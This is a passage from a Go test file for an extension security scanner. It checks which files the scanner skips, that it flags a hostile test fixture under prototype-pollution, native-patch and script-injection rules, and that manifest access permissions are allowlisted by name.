		by[f.File] = append(by[f.File], f.Rule)
	}
	has := func(file, rule string) bool {
		for _, x := range by[file] {
			if x == rule {
				return true
			}
		}
		return false
	}
	if !has("extensions/x/web/src/a.ts", "JS-STORAGE") || has("shell/s.ts", "JS-STORAGE") {
		t.Errorf("ext-only rules: %v", by)
	}
	if len(by["extensions/x/web/index.js"]) != 0 || len(by["tests/fixture.js"]) != 0 || len(by["node_modules/q/i.js"]) != 0 || len(by["core/x/a_test.go"]) != 0 {
		t.Errorf("must be skipped: %v", by)
	}
	if !has("core/x/a.go", "GO-CMD-INJECTION") {
		t.Errorf("%v", by)
	}
	r, _ = ScanRepo(root, RepoOptions{IncludeBuilt: true, IncludeTests: true})
	found := false
	for _, f := range r.Findings {
		if f.File == "extensions/x/web/index.js" {
			found = true
		}
	}
	if !found {
		t.Error("IncludeBuilt must scan build output")
	}
}

// The hostile extension of the isolation e2e test (tests/e2e/fixtures/evil-ext) is the scanner's own acceptance test: every
// family of attack it tries must be reported, and the package must not get through an enforcing gate.
func TestScannerCatchesTheHostileFixture(t *testing.T) {
	r, err := ScanTarget(filepath.Join("..", "..", "tests", "e2e", "fixtures", "evil-ext"), Options{})
	if err != nil {
		t.Fatal(err)
	}
	got := ids(r)
	for _, want := range []string{"JS-PROTO-POLLUTION", "JS-NATIVE-PATCH", "JS-SCRIPT-INJECT"} {
		if !got[want] {
			t.Errorf("%s not reported for the hostile fixture; got %v", want, got)
		}
	}
	if !r.Fails(High) {
		t.Fatal("the hostile fixture must fail the high threshold")
	}
}

// R129-07: every access-class permission a shipped first-party manifest asks for is decided by name in the built-in
// allowlist, and a permission nobody decided on is not covered by a neighbouring entry of the same extension.
func TestFirstPartyAccessPermissionsAreDecidedByName(t *testing.T) {
	al := DefaultAllowlist()
	read := func(perms ...string) map[string][]byte {
		b, _ := json.Marshal(map[string]any{"id": "nebula.access", "permissions": perms})
		return map[string][]byte{"nebula.json": b}
	}
	r := ScanFiles("t", read("access:admin", "access:share"), Options{Allowlist: al, Extension: "nebula.access", Ext: true})
	n := 0
	for _, f := range r.Findings {
		if f.Rule == "MAN-PERM-ACCESS" {
			n++
			if !f.Allowlisted {
				t.Errorf("the listed permission must be covered: %+v", f)
			}
		}
	}
	if n != 2 {
		t.Fatalf("want 2 findings, got %d", n)
	}
	for _, p := range []string{"agent:admin", "center:admin"} {
		r := ScanFiles("t", read(p), Options{Allowlist: al, Extension: "nebula.access", Ext: true})
		seen := false
		for _, f := range r.Findings {
			if f.Rule == "MAN-PERM-ACCESS" {
				seen = true
				if f.Allowlisted {
					t.Errorf("%s is not in the allowlist for nebula.access", p)
				}
			}
		}
		if !seen {
			t.Errorf("%s must still be reported", p)
		}
	}
	for _, e := range al.Entries {
		if e.Rule == "MAN-PERM-ACCESS" && e.Contains == "" {
			t.Errorf("entry for %s must name the permission it covers", e.Extension)
		}
	}
}
